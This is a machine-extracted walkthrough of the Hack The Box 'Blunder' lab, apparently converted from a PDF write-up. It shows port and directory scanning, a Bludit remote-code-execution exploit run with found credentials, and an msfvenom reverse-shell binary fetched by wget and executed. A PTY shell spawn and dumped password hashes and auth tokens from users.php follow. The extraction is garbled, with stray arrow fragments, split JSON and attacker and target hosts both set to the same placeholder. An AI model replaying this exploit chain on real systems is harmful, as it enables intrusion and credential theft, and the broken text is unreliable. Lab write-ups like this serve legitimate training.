# Blunder - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD2C2FC6C1134BD2`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Blunder/blunder-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Blunder/blunder-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Blunder - Write-up.

## Concept

Reproduce the documented solution for Blunder - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Blunder - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- scan for port and service discovery:
- 2020-10-17
- It seems the CMS could be exploitable but we don’t know the version we have yet.
- now:

## Tools

nmap, ffuf, wget, python, file, tcpdump, git

## Phases

### recon: scan for port and service discovery:

, →

```bash
Nmap scan report for {target_ip}
Host is up (0.11s latency).
Not shown: 65533 filtered ports
PORT
STATE SERVICE VERSION
21/tcp closed ftp
80/tcp open
http
Apache httpd 2.4.41 ((Ubuntu))
|_http-generator: Blunder
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Blunder | A blunder of interesting facts
```

**Expected:** # Nmap 7.80 scan initiated Fri Jun 12 13:20:17 2020 as: nmap -sSVC -p- -oA nmap_full
{target_ip}
...
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Jun 12 14:23:47 2020 -- 1 IP address (1 host up) scanned in 3809.57 seconds

### analysis: 2020-10-17

→ , → , , → , →

**Expected:** $ ffuf -u http://bundler.htb/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt -e
...
.txt,.html,.php -fc 403
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.2.0-git
________________________________________________
...
:: Method
: GET
:: URL
: http://bundler.htb/FUZZ
:: Wordlist
: FUZZ:
/home/noraj/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt
...
:: Extensions
: .txt .html .php
:: Follow redirects : true
:: Calibration
: false
:: Timeout
: 10
:: Threads
: 40
:: Matcher
: Response status: 200,204,301,302,307,401,403
:: Filter
: Response status: 403
________________________________________________
...
admin
[Status: 200, Size: 2385, Words: 106, Lines: 71]
install.php
[Status: 200, Size: 30, Words: 5, Lines: 1]
about
[Status: 200, Size: 3280, Words: 225, Lines: 106]
0
[Status: 200, Size: 7561, Words: 794, Lines: 171]
robots.txt
[Status: 200, Size: 22, Words: 3, Lines: 2]
todo.txt
[Status: 200, Size: 118, Words: 20, Lines: 5]
rev.php
[Status: 200, Size: 0, Words: 1, Lines: 1]
usb
[Status: 200,

### exploitation: It seems the CMS could be exploitable but we don’t know the version we have yet.

→ , → , , →

**Expected:** $ searchsploit Bludit --id
----------------------------------------------------------------------------------
---------------------------------
...
Exploit Title
| EDB-ID
----------------------------------------------------------------------------------
---------------------------------
...
Bludit 3.9.12 - Directory Traversal
| 48568
Bludit - Directory Traversal Image File Upload (Metasploit)
| 47699
bludit Pages Editor 3.0.0 - Arbitrary File Upload
| 46060
----------------------------------------------------------------------------------
---------------------------------
...
Shellcodes: No Results

### analysis: now:

→ ,

**Expected:** $ searchsploit -p 48568
Exploit: Bludit 3.9.12 - Directory Traversal
URL: https://www.exploit-db.com/exploits/48568
Path: /usr/share/exploitdb/exploits/php/webapps/48568.py
File Type: Python script, ASCII text executable, with very long lines, with CRLF line
terminators
...
$ cp /usr/share/exploitdb/exploits/php/webapps/48568.py .

### analysis: execute a command:

, →

**Expected:** $ python 48568.py -u http://{target_ip} -user fergus -pass RolandDeschain -c 'wget
http://{target_ip}:8888'
...
...
...
CVE-2019-16113 CyberVaca

### analysis: ):

, →

**Expected:** $ msfvenom -a x64 --platform linux -p linux/x64/shell_reverse_tcp LHOST={target_ip} LPORT=9999
-f elf > revshell.elf
...
No encoder specified, outputting raw payload
Payload size: 74 bytes
Final size of elf file: 194 bytes

### exploitation: Upload & execute our reverse shell:

, →

**Expected:** $ python 48568.py -u http://{target_ip} -user fergus -pass RolandDeschain -c 'wget
http://{target_ip}:8888/revshell.elf && chmod +x revshell.elf && ./revshell.elf'
...
...
...
CVE-2019-16113 CyberVaca
...
[+] csrf_token: 1f60ba2db4a30cade52205468c95b5f33e408bc3
[+] cookie: 3a679ict7buj7aqkmff6e132f3
[+] csrf_token: 6c3f1bf1c0455dfabb3c539367629f6cb21298da
[+] Uploading ggllqvlr.jpg

### exploitation: And we obtain a shell:

→ ,

```python
INFO: Client connected from {target_ip}:53416 (family 2/IPv4, TCP)
```

**Expected:** which python
/usr/bin/python
...
www-data@blunder:/var/www/bludit-3.9.2/bl-content/tmp$ uname -a
Linux blunder 5.3.0-53-generic #47-Ubuntu SMP Thu May 7 12:18:16 UTC 2020 x86_64 x86_64 x86_64
GNU/Linux
...
www-data@blunder:/var/www/bludit-3.9.2/bl-content/tmp$ cat /etc/os-release
NAME="Ubuntu"
VERSION="19.10 (Eoan Ermine)"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 19.10"
VERSION_ID="19.10"
HOME_URL="https://www.ubuntu.com/"
SUPPORT_URL="https://help.ubuntu.com/"
BUG_REPORT_URL="https://bugs.launchpad.net/ubuntu/"
PRIVACY_POLICY_URL="https://www.ubuntu.com/legal/terms-and-policies/privacy-policy"
VERSION_CODENAME=eoan
UBUNTU_CODENAME=eoan
...
www-data@blunder:/var/www/bludit-3.9.2/bl-content/tmp$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### exploitation: And we obtain a shell: (command 2)

→ ,

```python
python -c 'import pty;pty.spawn("/bin/bash")'
```

**Expected:** which python
/usr/bin/python
...
www-data@blunder:/var/www/bludit-3.9.2/bl-content/tmp$ uname -a
Linux blunder 5.3.0-53-generic #47-Ubuntu SMP Thu May 7 12:18:16 UTC 2020 x86_64 x86_64 x86_64
GNU/Linux
...
www-data@blunder:/var/www/bludit-3.9.2/bl-content/tmp$ cat /etc/os-release
NAME="Ubuntu"
VERSION="19.10 (Eoan Ermine)"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 19.10"
VERSION_ID="19.10"
HOME_URL="https://www.ubuntu.com/"
SUPPORT_URL="https://help.ubuntu.com/"
BUG_REPORT_URL="https://bugs.launchpad.net/ubuntu/"
PRIVACY_POLICY_URL="https://www.ubuntu.com/legal/terms-and-policies/privacy-policy"
VERSION_CODENAME=eoan
UBUNTU_CODENAME=eoan
...
www-data@blunder:/var/www/bludit-3.9.2/bl-content/tmp$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### analysis: Let’s see in the database of the app:

@ var

**Expected:** $ www-data
...
blunder:/
...
/www/bludit
-3
.
9.2
$ cat bl-content/databases/users.php

{
"admin"
: {
"nickname"
:
"Admin"
,
"firstName"
:
"Administrator"
,
"lastName"
:
""
,
"role"
:
"admin"
,
"password"
:
"bfcc887f62e36ea019e3295aafb8a3885966e265"
,
"salt"
:
"5dde2887e7aca"
,
"email"
:
""
,
"registered"
:
"2019-11-27 07:40:55"
,
"tokenRemember"
:
""
,
"tokenAuth"
:
"b380cb62057e9da47afce66b4615107d"
,
"tokenAuthTTL"
:
"2009-03-15 14:00"
,
"twitter"
:
""
,
"facebook"
:
""
,
"instagram"
:
""
,
"codepen"
:
""
,
"linkedin"
:
""
,
"github"
:
""
,
"gitlab"
:
""
}
,
"fergus"
: {
"firstName"
:
""
,
"lastName"
:
""
,
"nickname"
:
""
,
"description"
:
""
,
"role"
:
"author"
,
"password"
:
"be5e169cdf51bd4c878ae89a0a89de9cc0c9d8c7"
,
"salt"
:
"jqxpjfnv"
,
"email"
:
""
,
"registered"
:
"2019-11-27 13:26:44"
,
"tokenRemember"
:
""
,
"tokenAuth"
:
"0e8011811356c0c5bd2211cba8c50471"
,
"tokenAuthTTL"
:
"2009-03-15 14:00"
,
"twitter"
:
""
,
"facebook"
:
""
,
"codepen"
:
""

### analysis: chance the account re-use the same password.

@ var

**Expected:** www-data
...
blunder:/
...
/www/bludit
-3
.
10.0
a/bl-content/databases$ cat users.php

{
"admin"
: {
"nickname"
:
"Hugo"
,
"firstName"
:
"Hugo"
,
"lastName"
:
""
,
"role"
:
"User"
,
"password"
:
"faca404fd5c0a31cf1897b823c695c85cffeb98d"
,
"email"
:
""
,
"registered"
:
"2019-11-27 07:40:55"
,
"tokenRemember"
:
""
,
"tokenAuth"
:
"b380cb62057e9da47afce66b4615107d"
,
"tokenAuthTTL"
:
"2009-03-15 14:00"
,
"twitter"
:
""
,
"facebook"
:
""
,
"instagram"
:
""
,
"codepen"
:
""
,
"linkedin"
:
""
,
"github"
:
""
,
"gitlab"
:
""
}
}

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Blunder/blunder-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Blunder/blunder-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
